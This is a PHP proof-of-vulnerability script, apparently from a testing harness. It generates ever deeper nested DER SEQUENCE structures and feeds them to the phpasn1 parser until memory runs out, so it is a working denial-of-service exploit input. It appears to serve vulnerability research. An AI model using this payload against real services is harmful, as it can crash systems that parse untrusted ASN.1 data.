<?php
declare(strict_types=1);
/* PoV: phpasn1 / nested_seq — n nested DEFINITE-length SEQUENCEs (0x30 LEN) around a NULL leaf; lib has no indefinite support
 * Amplifier: n nested DEFINITE-length SEQUENCEs (0x30 LEN) around a NULL leaf; lib has no indefinite support
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/01-nested-seq/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function generate(int $n): string {
    $der_len = function (int $len): string {
    if ($len < 0x80) {
        return chr($len);
    }
    $bytes = '';
    for ($v = $len; $v > 0; $v >>= 8) {
        $bytes = chr($v & 0xff) . $bytes;
    }
    return chr(0x80 | strlen($bytes)) . $bytes;
};
$payload = "\x05\x00";
for ($i = 0; $i < $n; $i++) {
    $payload = "\x30" . $der_len(strlen($payload)) . $payload;
}
return $payload;
}

function consume(string $data): void {
    $d = $data;
\FG\ASN1\ASNObject::fromBinary($d);
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
